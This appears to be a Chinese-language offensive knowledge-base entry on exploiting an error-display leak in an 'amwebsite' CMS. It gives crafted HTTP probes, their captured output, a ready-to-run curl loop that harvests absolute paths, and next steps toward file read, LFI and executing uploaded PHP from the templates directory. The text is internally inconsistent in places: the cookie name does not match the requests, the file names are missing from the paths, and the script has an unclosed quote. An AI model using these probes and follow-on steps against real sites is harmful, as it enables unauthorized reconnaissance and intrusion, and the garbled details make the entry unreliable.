# amwebsite CMS display_errors=On → 绝对路径 + 源码行号泄露

## 0. 判定（指纹）
正文出现 `/www/wwwroot/site/` 或 `/www/wwwroot/site/` 且带 `on line N` ⇒ amwebsite CMS + `display_errors=On`。

## 1. 入口 A：畸形 CMS_Session_ID（泄露 docroot 与 session save_path）
```
GET / HTTP/2
Host: <TARGET>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/203.0.113.143 Safari/537.36
Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
```
实测（www.target74.example.com，200 / 260453B）正文首部：
```
<b>Warning</b>: session_start: The session id is too long or contains illegal characters, valid characters are a-z, A-Z, 0-9 and '-,' in <b>/www/wwwroot/site/ on line <b>88</b>
<b>Warning</b>: session_start: Failed to read session data: files (path: /www/wwwroot/site/) in <b>/www/wwwroot/site/ on line <b>88</b>
```
要点：Cookie 名 `CMS_Session_ID` 即该 CMS 特征；`. ` 这类非法字符直接进 `session_start`，失败分支未被抑制。

## 2. 入口 B：直连模板分片（给出 home 子目录绝对路径）
```
GET /templates/default/index/index.php HTTP/2
Host: <TARGET>
User-Agent: <同上>
```
实测（200 / 929B）：
```
<b>Fatal error</b>: Uncaught Error: Call to undefined function C in <b>/www/wwwroot/site/ on line <b>32</b> Stack trace: #0 {main}
```
要点：模板分片可被独立执行，缺少框架引导函数 `C` → 抛未捕获异常。这是同构指纹，也说明 `templates/` 未做 PHP 执行隔离。

## 3. 入口 C：业务路由喂非数字段（证明参数进算术运算）
```
GET /list/12码中特图/abc HTTP/2
Host: <TARGET>
User-Agent: <同上>
```
实测（200 / 7481B）模板内嵌两条：
```
<b>Warning</b>: A non-numeric value encountered in <b>/www/wwwroot/site/ on line <b>61</b>
<b>Warning</b>: A non-numeric value encountered in <b>/www/wwwroot/site/ on line <b>74</b>
```
要点：`page` 段（`abc`）进入 `+/-/*` 之类的运算 → 该参数不是 SQL 拼接点，注入方向应排除，转而看模板/文件路径方向。

## 4. 入口 D：直连 list.php
```
GET /templates/default/index/list.php HTTP/2
Host: <TARGET>
User-Agent: <同上>
```
实测（200 / 2055B）：`Warning: Invalid argument supplied for foreach ... /www/wwwroot/site/`

## 5. 一键脚本
```bash
T=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/203.0.113.143 Safari/537.36'
for p in "/" "/templates/default/index/index.php" "/templates/default/index/list.php" "/list/12%E7%A0%81%E4%B8%AD%E7%89%B9%E5%9B%BE/abc"; do
 echo "=== $p"
 curl -s -k -o /tmp/r.html -w '%{http_code} %{size_download}\n' "$T$p" \
 -H "User-Agent: $UA" -H 'Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
 grep -aoE '(<b>)?/(www/wwwroot|[a-zA-Z0-9_/.-]+\.php)(</b>)? on line <b>?[0-9]+' /tmp/r.html | sort -u
 sleep 3
done
```
判据：至少一条输出 `... .php on line N`；否则判不成立（见 usage 的失败原因）。

## 6. 判据与失败原因
- 成立：`/www/wwwroot/site/ .php on line N` 出现，且路径前缀在多个入口间一致。
- 不成立：只出 `Warning`/`Fatal error` 文本而无绝对路径（error 显示被关或指向日志）；被 Cloudflare 地区拦（403/挑战页）；被反代抹平。

## 7. 后续可接方向（基于本泄露的落点）
- 精确 docroot ⇒ 任意文件读取 / LFI 的路径推导（`/www/wwwroot/site/` 可读性、`home/templates/default/` 可写性）。
- `templates/*.php` 可独立执行 ⇒ 若有上传/写入面落到模板目录，即可直接当 PHP 执行。
- 错误页本身可作为存在性 oracle：传不同参数观察行号推进（见 KB「行号 oracle 参数隔离法」）。

## 8. 脱敏说明
仅保留技术形态；Cookie 值、目标内部其它资产名不保留。
